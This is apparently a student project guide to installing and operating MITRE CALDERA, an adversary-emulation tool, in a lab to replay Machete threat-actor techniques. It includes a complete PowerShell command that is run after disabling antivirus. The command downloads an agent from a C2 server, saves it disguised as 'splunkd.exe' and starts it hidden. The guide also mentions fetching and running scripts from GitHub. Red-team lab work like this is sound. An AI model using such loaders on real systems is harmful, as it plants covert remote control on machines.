Reference: https://caldera.readthedocs.io/en/latest/Installing-CALDERA.html

# Installation
CALDERA is a tool releasted by MITRE. It is a threat emulation program that heavily utilizes the TTPs outlined in the MITRE ATT&CK framework. In the context of this project, CALDERA helped us to automate our three TTPs. Installation of CALDERA is very simple:
1. `git clone https://github.com/mitre/caldera.git --recursive`
2. `cd caldera`
3. `pip3install -r requirements.txt`
4. `python3 server.py --insecure`
<br>💡 We needed to install python3 and python3-pip 
<br>💡 Find password for red in caldera/conf/local.yml

## Login
1. Browse to 127.0.0.1:8888 
2. Username: red
3. Password is located in `caldera/conf/local.yml`

# How to use CALDERA
## Agents
### Agent Install

Agent install is earily similar to wazuh:
1. Click deploy an agent 
2. Choose which OS your agent is on (Windows) 
3. Choose which type of CALDERA agent to install (sandcat)
4. Configure the agent's contact to be the c2 server, which is mgmt01 (172.16.150.10) <br>
Reference: https://readthedocs.org/projects/caldera/downloads/pdf/latest/\
<br>![image](https://user-images.githubusercontent.com/71150744/235331353-23d77ee8-38f0-4640-8f93-a7af90a165b7.png)


On the client: 
1. Turn off Windows Anti-virus real-time protection
2. Run the provided command 
<pre>
$server="http://172.16.150.10:8888";$url="$server/file/download";$wc=New-Object System.Net.WebClient;$wc.Headers.add("platform","windows");$wc.Headers.add("file","sandcat.go");$wc.Headers.add("gocat-extensions", "");$data=$wc.DownloadData($url);get-process | ? {$_.modules.filename -like "C:\Users\Public\splunkd.exe"} | stop-process -f;rm -force "C:\Users\Public\splunkd.exe" -ea ignore;[io.file]::WriteAllBytes("C:\Users\Public\splunkd.exe",$data) | Out-Null;Start-Process -FilePath C:\Users\Public\splunkd.exe -ArgumentList "-server $server -group red" -WindowStyle hidden;
</pre>
3. Done!
<br>![image](https://user-images.githubusercontent.com/71150744/235331283-2cbbf8d8-536f-43b9-b3ad-64ce74995f1f.png)

## Abilities
Abilities are the CMD/PowerShell/bash commands that will be run on the agents. Calerda comes with many, many pre-configured abilities. You can add your own custom abilities, or you can edit the pre-existing ones. In this case, we have edited some pre-configured abilities, as well as created our own. Our own abilities are denoted with the (Project) name.
<br>![image](https://user-images.githubusercontent.com/71150744/235331596-732237e5-9928-4f8e-b817-c56c0486dbc0.png)

## Adversaries
Once you have created your abilities, it is time to create an adversary profile. Abilities can be added to the adversary profile. The order of abilities can be changed here. Additionally, abilities can be edited here. We have created some "Machete TTP-X" adversaries to display certain TTPS from this threat actor.
<br>![image](https://user-images.githubusercontent.com/71150744/235331618-fbc11fce-2f16-4c92-b257-b255f227b815.png)

## Operations
The operations tab is where you manage your running emulations. You create operations by selecting the desired adversary (some are pre-configured, but we made our own). Then, abilities will run as defined in the "Adversaries" tab. 
<br>![image](https://user-images.githubusercontent.com/71150744/235331569-fe4d0d95-c324-44fa-b036-ce68e4d651f5.png)

### Cleanup 
Once an operation has run its course, you can click the "Stop" button. This will initiate the cleanup phase of the operation. Each ability has the option to include a cleanup command. This is a very good option, as some commands will not run properly if the file it wants to create already exists. Additionally, this provides another layer of realism, as threat actors generally try to erase evidence of their actions. 

# Conclusion
## Advantages
<p>We chose to use CALDERA for this project because it provided a few distinct advantages for us. First, it provides some layers of realism through its structure. We are able to simulate a Command and Control (C2) server, controlling a compromised host. Additionally, CALDERA provides a means of cleanup, which is a crucial step threat actors take to hide their activity. 
<p>Another advantage is the automation that CALDERA provides. Configuring abilities, cleanup, adversaries, and operations can take time upfront (especially when you are experienting with custom abilities). But once an operation is successful, it is very quick and easy to repeat the process. Furthermore, the automated cleanup post-operation makes the entire process easier. This is an ideal situation for our demo video, as it ensures that everything will go according to plan. 

## Constraints 
<p>There are some constraints that CALDERA poses. The first of which is that CALDERA typically uses one-line commands to execute its abilities. This means that, when creating custom abilities, every command must be converted into one line. In the end, this was not so bad. However, we did run into a situation where we absolutely needed to use a PowerShell script. In a bright moment, we thought to make use of the `Invoke-WebRequest` PowerShell cmdlet to grab our script from GitHub and execute it. 
<p>The other major constraint that held us back is that the permissions of the PowerShell/CMD prompt are difficult to control. By default, the prompt is run as the user that installed the agent. If an administrative prompt was used to install the agent, the prompt will also have elevated privileges. Luckily, you have complete control over the type of prompt that is used, whether it is CMD or PowerShell (for Windows). 

## Unrealistic Factor
<p>Using CALDERA was slightly unrealistic because we already had access to the machines. We were easily able to easily deploy the agent on our workstation with elevated privileges. Generally, an attacker would first need to gain a foothold in the environment, and then elevate privileges by exploiting some type of security hole or vulnerability. For the purposes of this assignment, however, this phase is not necessary. 